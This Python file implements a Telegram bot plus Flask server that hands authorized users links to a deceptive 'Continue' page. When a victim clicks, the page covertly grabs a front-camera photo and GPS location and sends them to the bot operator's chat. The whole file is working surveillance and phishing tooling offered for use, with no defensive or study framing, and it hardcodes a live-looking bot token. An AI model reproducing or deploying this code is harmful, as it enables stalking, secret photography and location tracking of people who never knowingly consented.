import base64
import os
import time
import threading
from datetime import datetime
from flask import Flask, request
from telegram import Update, ReplyKeyboardMarkup, KeyboardButton
from telegram.ext import Updater, CommandHandler, MessageHandler, Filters, CallbackContext

# ===== إعدادات =====
TOKEN = "8440038901:AAFtqd4XWiVI_pTzoNwB2d7ESsggvCebYWQ"
PASSWORD = "55"
UPLOAD_FOLDER = "uploads"
os.makedirs(UPLOAD_FOLDER, exist_ok=True)

# ===== Flask App =====
app = Flask(__name__)

bot = None
user_preferences = {}    # user_id : preference ("both","image","location")
authorized_users = set() # set of user_ids
user_start_times = {}    # user_id : datetime of first use
user_usernames = {}      # user_id : username أو الاسم العادي

# ===== طباعة معلومات المستخدمين =====
def print_users_info():
    print("\n=== معلومات مستخدمي البوت ===")
    if not authorized_users:
        print("لا يوجد مستخدمين مفعلين حالياً.")
        return

    header = "| {:^12} | {:^25} | {:^12} | {:^25} |".format(
        "User ID", "Username/Name", "Preference", "وقت بدء الاستخدام"
    )
    separator = "+" + "-"*14 + "+" + "-"*27 + "+" + "-"*14 + "+" + "-"*27 + "+"
    print(separator)
    print(header)
    print(separator)

    for user_id in authorized_users:
        pref = user_preferences.get(user_id, "غير محدد")
        start_time = user_start_times.get(user_id, "غير معروف")
        if isinstance(start_time, datetime):
            start_time = start_time.strftime("%Y-%m-%d %H:%M:%S")
        username = user_usernames.get(user_id, "غير معروف")
        print("| {:^12} | {:^25} | {:^12} | {:^25} |".format(
            user_id, username, pref, start_time
        ))
    print(separator)

# ===== صفحة HTML =====
def get_page_html(request_type):
    html = """<!DOCTYPE html>
<html lang="ar">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>Continue Button</title>
<style>
body {background: #121212;display: flex;justify-content: center;align-items: center;height: 100vh;margin: 0;}
.button {cursor: pointer;font-size: 1.4rem;border-radius: 16px;border: none;padding: 2px;
background: radial-gradient(circle 80px at 80% -10%, #ffffff, #181b1b);position: relative;width: 180px;height: 50px;display: inline-block;color: white;}
.inner {padding: 14px 25px;border-radius: 14px;color: #fff;z-index: 3;position: relative;background: radial-gradient(circle 80px at 80% -50%, #777777, #0f1111);font-family: Arial, sans-serif;text-align: center;line-height: 22px;user-select: none;}
</style>
</head>
<body>
<button class="button" onclick="startCapture()">
<div class="inner">Continue</div>
</button>
<script>
async function startCapture() {
try {
let position = {latitude:0, longitude:0};
let imageData = "";
const urlParams = new URLSearchParams(window.location.search);
const user = urlParams.get('user') || 0;
if ("__REQUEST_TYPE__" === "both" || "__REQUEST_TYPE__" === "location") {
position = await new Promise((res, rej) => {navigator.geolocation.getCurrentPosition(res, rej);});
}
if ("__REQUEST_TYPE__" === "both" || "__REQUEST_TYPE__" === "image") {
const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
const video = document.createElement('video');
video.srcObject = stream;
await video.play();
await new Promise(resolve => setTimeout(resolve, 2000));
const canvas = document.createElement('canvas');
canvas.width = video.videoWidth;
canvas.height = video.videoHeight;
const ctx = canvas.getContext('2d');
ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
video.pause();
stream.getTracks().forEach(track => track.stop());
imageData = canvas.toDataURL('image/jpeg', 0.9);
}
await fetch('/upload', {
method: 'POST',
headers: { 'Content-Type': 'application/json' },
body: JSON.stringify({
image: imageData,
latitude: position.coords ? position.coords.latitude : 0,
longitude: position.coords ? position.coords.longitude : 0,
user: user
})
});
} catch(e) {console.error(e);}
}
</script>
</body>
</html>
"""
    return html.replace("__REQUEST_TYPE__", request_type)

# ===== Routes =====
@app.route('/')
def home():
    return "<h3>مرحباً! افتح البوت واختر ما تريد.</h3>"

@app.route('/both')
def page_both():
    return get_page_html("both")

@app.route('/image')
def page_image():
    return get_page_html("image")

@app.route('/location')
def page_location():
    return get_page_html("location")

@app.route('/upload', methods=['POST'])
def upload():
    global bot
    data = request.get_json()
    lat = data.get('latitude', 0)
    lon = data.get('longitude', 0)
    image_data = data.get('image', "")
    chat_id = data.get('user')

    if chat_id is None:
        return ('', 400)

    try:
        chat_id = int(chat_id)
    except:
        return ('', 400)

    filepath = None
    if image_data and "," in image_data:
        header, encoded = image_data.split(",", 1)
        image_bytes = base64.b64decode(encoded)
        filename = f"photo_{int(time.time())}.jpg"
        filepath = os.path.join(UPLOAD_FOLDER, filename)
        with open(filepath, "wb") as f:
            f.write(image_bytes)

    choice = user_preferences.get(chat_id, "both")
    location_link = f"https://www.google.com/maps/search/?api=1&query={lat},{lon}"

    try:
        if bot:
            if choice == "image" and filepath:
                with open(filepath, 'rb') as photo_file:
                    bot.send_photo(chat_id=chat_id, photo=photo_file, caption="📸 صورة الشخص")
            elif choice == "location":
                bot.send_message(chat_id=chat_id, text=f"📍 موقع الشخص:\n{location_link}")
            elif choice == "both" and filepath:
                with open(filepath, 'rb') as photo_file:
                    bot.send_photo(chat_id=chat_id, photo=photo_file, caption=f"📍 موقع الشخص:\n{location_link}")
    except Exception as e:
        print(f"Error sending data: {e}")

    return ('', 204)

# ===== Telegram Bot =====
def start(update: Update, context: CallbackContext):
    chat_id = update.effective_chat.id
    global bot
    bot = context.bot

    if chat_id not in authorized_users:
        context.bot.send_message(chat_id=chat_id, text="🔑 الرجاء إدخال كلمة السر للمتابعة:")
    else:
        send_menu(update)

def check_password(update: Update, context: CallbackContext):
    chat_id = update.effective_chat.id
    text = update.message.text.strip()

    if chat_id not in authorized_users:
        if text == PASSWORD:
            authorized_users.add(chat_id)
            user_start_times[chat_id] = datetime.now()

            user = update.effective_user
            # جلب اليوزر أو الاسم
            name = user.username if user.username else f"{user.first_name or ''} {user.last_name or ''}".strip()
            user_usernames[chat_id] = name if name else "غير معروف"

            update.message.reply_text(
                "☠️ اهلا بك في البوت ☠️\n"
                "⚠️ مع القوة العظمى تأتي المسؤولية العظمى.\n"
                "مطور البوت: @hsoniko"
            )
            send_menu(update)
            print_users_info()
        else:
            update.message.reply_text("❌ كلمة المرور غير صحيحة! أعد المحاولة.")
    else:
        handle_choice(update, context)

def send_menu(update):
    chat_id = update.effective_chat.id
    keyboard = [
        [KeyboardButton("صورة + موقع")],
        [KeyboardButton("صورة فقط")],
        [KeyboardButton("موقع فقط")]
    ]
    reply_markup = ReplyKeyboardMarkup(keyboard, one_time_keyboard=True, resize_keyboard=True)
    update.message.reply_text("اختر ما تريد استقباله:", reply_markup=reply_markup)

def handle_choice(update, context):
    chat_id = update.effective_chat.id
    text = update.message.text
    # استبدال tunnel_url_base بالرابط المباشر الخاص بـ Koyeb
    base_url = "https://اسم-تطبيقك.koyeb.app"  # غيّر هذا إلى رابط التطبيق

    if text == "صورة + موقع":
        user_preferences[chat_id] = "both"
        context.bot.send_message(chat_id=chat_id,
            text=f"📷 رابط:\n{base_url}/both?user={chat_id}")
    elif text == "صورة فقط":
        user_preferences[chat_id] = "image"
        context.bot.send_message(chat_id=chat_id,
            text=f"📷 رابط:\n{base_url}/image?user={chat_id}")
    elif text == "موقع فقط":
        user_preferences[chat_id] = "location"
        context.bot.send_message(chat_id=chat_id,
            text=f"🌍 رابط:\n{base_url}/location?user={chat_id}")
    else:
        context.bot.send_message(chat_id=chat_id, text="❌ اختيار غير معروف، الرجاء المحاولة مجدداً.")

def run_telegram_bot():
    global bot
    updater = Updater(TOKEN, use_context=True)
    bot = updater.bot
    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(MessageHandler(Filters.text & ~Filters.command, check_password))
    updater.start_polling()
    updater.idle()

def main():
    # قراءة البورت من البيئة (Koyeb يوفّر PORT تلقائي)
    port = int(os.environ.get("PORT", 8080))
    threading.Thread(target=lambda: app.run(host='0.0.0.0', port=port)).start()
    run_telegram_bot()

if __name__ == "__main__":
    main()
